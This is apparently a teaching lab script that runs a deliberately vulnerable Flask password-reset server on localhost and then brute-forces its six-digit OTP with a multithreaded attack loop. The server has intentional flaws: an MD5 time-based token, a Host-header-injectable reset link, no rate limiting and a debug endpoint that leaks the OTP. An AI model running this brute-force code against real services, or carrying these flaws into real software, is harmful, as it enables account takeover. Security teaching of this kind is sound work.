"""
Part B — Full Lab Runner
Starts the vulnerable Flask server in a background thread, then launches the
OTP brute-force attack — both in the same process so nothing gets killed.

Run:  python run_attack.py
"""

import hashlib, time, random, threading, sys
from concurrent.futures import ThreadPoolExecutor, as_completed

# ── 1. Start the Flask server in a daemon thread ─────────────────────────────
import requests as _req   # imported early to validate it's present

from flask import Flask, request as freq, jsonify, render_template_string

app = Flask(__name__)

USERS = {"victim@example.com": {"id": 1, "password": "hunter2"}}
TOKEN_STORE = {}
OTP_STORE   = {}

@app.route("/")
def index():
    return "<h2>Vulnerable Reset Lab — running</h2><p>POST /forgot-otp to get an OTP</p>"

@app.route("/forgot", methods=["POST"])
def forgot():
    email = freq.form["email"]
    user  = USERS.get(email)
    if not user:
        return "No such user", 404
    # VULN: weak MD5 token, no expiry, Host-header injectable link
    token = hashlib.md5((email + str(int(time.time()))).encode()).hexdigest()
    TOKEN_STORE[user["id"]] = {"value": token, "expires": None}
    link = f"http://{freq.host}/reset?token={token}"
    print(f"\n[SIMULATED EMAIL -> {email}]\n  Link: {link}\n", flush=True)
    return f"Reset link sent. Simulated email link: <a href='{link}'>{link}</a>", 200

@app.route("/forgot-otp", methods=["POST"])
def forgot_otp():
    email = freq.form["email"]
    user  = USERS.get(email)
    if not user:
        return "No such user", 404
    otp = f"{random.randint(0, 999999):06d}"
    OTP_STORE[user["id"]] = {"otp": otp, "expires": time.time()+600, "used": False}
    print(f"\n[SIMULATED EMAIL -> {email}]\n  OTP: {otp}\n", flush=True)
    return "OTP sent! <a href='/'>Back</a>", 200

@app.route("/verify-otp", methods=["POST"])
def verify_otp():
    # NO rate-limiting, NO lockout — intentionally vulnerable
    email = freq.form.get("email", "")
    otp   = freq.form.get("otp", "")
    user  = USERS.get(email)
    if not user:
        return "No such user", 404
    stored = OTP_STORE.get(user["id"])
    if not stored:
        return "No OTP requested", 400
    if stored["otp"] == otp:
        return "password reset allowed", 200
    return "Invalid OTP", 401

@app.route("/debug/otp")
def debug_otp():
    return jsonify({str(k): v for k, v in OTP_STORE.items()})

def _run_server():
    import logging
    log = logging.getLogger("werkzeug")
    log.setLevel(logging.ERROR)          # suppress request logs during attack
    # threaded=True allows concurrent requests — critical for multi-threaded attack
    app.run(port=5000, use_reloader=False, debug=False, threaded=True)

server_thread = threading.Thread(target=_run_server, daemon=True)
server_thread.start()

# Wait until the server is accepting connections
import urllib.request, urllib.error
for _ in range(20):
    try:
        urllib.request.urlopen("http://127.0.0.1:5000/", timeout=1)
        break
    except Exception:
        time.sleep(0.3)

print("=" * 60)
print("  Flask server ready at http://127.0.0.1:5000")
print("=" * 60)

# ── 2. Request a fresh OTP ───────────────────────────────────────────────────
TARGET_URL = "http://127.0.0.1:5000/verify-otp"
EMAIL      = "victim@example.com"

print("\n[*] Requesting fresh OTP from server ...")
r = _req.post("http://127.0.0.1:5000/forgot-otp", data={"email": EMAIL})
print(f"    Server: {r.status_code} — {r.text.strip()[:60]}")

# Read the OTP from the debug endpoint so we can confirm later
try:
    dbg_resp = _req.get("http://127.0.0.1:5000/debug/otp", timeout=3)
    dbg = dbg_resp.json()
    actual_otp = dbg.get("1", {}).get("otp", "???")
except Exception:
    actual_otp = "???"
print(f"    (Ground-truth OTP from server: {actual_otp} — for verification only)")

# ── 3. Brute-force ───────────────────────────────────────────────────────────
THREADS = 20
found_event = threading.Event()
found_otp   = [None]
lock        = threading.Lock()
attempts    = [0]

_local = threading.local()
def get_session():
    if not hasattr(_local, "s"):
        _local.s = _req.Session()
    return _local.s

def try_otp(candidate):
    if found_event.is_set():
        return None
    otp_str = f"{candidate:06d}"
    try:
        resp = get_session().post(
            TARGET_URL,
            data={"email": EMAIL, "otp": otp_str},
            timeout=5,
        )
    except _req.RequestException:
        return None
    with lock:
        attempts[0] += 1
        if attempts[0] % 10_000 == 0:
            print(f"    Tried {attempts[0]:>7,} candidates ...", flush=True)
    if resp.status_code == 200 and "password reset allowed" in resp.text:
        found_event.set()
        return otp_str
    return None

print(f"\n[*] Starting brute-force with {THREADS} threads (000000 -> 999999) ...")
print("-" * 56)
start = time.time()

with ThreadPoolExecutor(max_workers=THREADS) as pool:
    futures = {pool.submit(try_otp, c): c for c in range(1_000_000)}
    for future in as_completed(futures):
        result = future.result()
        if result is not None:
            found_otp[0] = result
            break

elapsed = time.time() - start

# ── 4. Results ───────────────────────────────────────────────────────────────
print("-" * 56)
if found_otp[0]:
    print(f"[+] SUCCESS!")
    print(f"    Recovered OTP  : {found_otp[0]}")
    print(f"    Ground-truth   : {actual_otp}  {'MATCH' if found_otp[0]==actual_otp else 'MISMATCH'}")
    print(f"    Attempts made  : {attempts[0]:,}")
    print(f"    Elapsed time   : {elapsed:.2f} seconds")
    print(f"    Request rate   : {attempts[0]/elapsed:,.0f} req/s")
    confirm = _req.post(TARGET_URL, data={"email": EMAIL, "otp": found_otp[0]})
    print(f"\n[+] Final confirm  : HTTP {confirm.status_code} — {confirm.text.strip()}")
else:
    print("[-] OTP not found in 000000-999999")
    print(f"    Elapsed: {elapsed:.2f}s  |  Attempts: {attempts[0]:,}")

print("\n[*] Attack complete. Exiting.")
sys.exit(0)
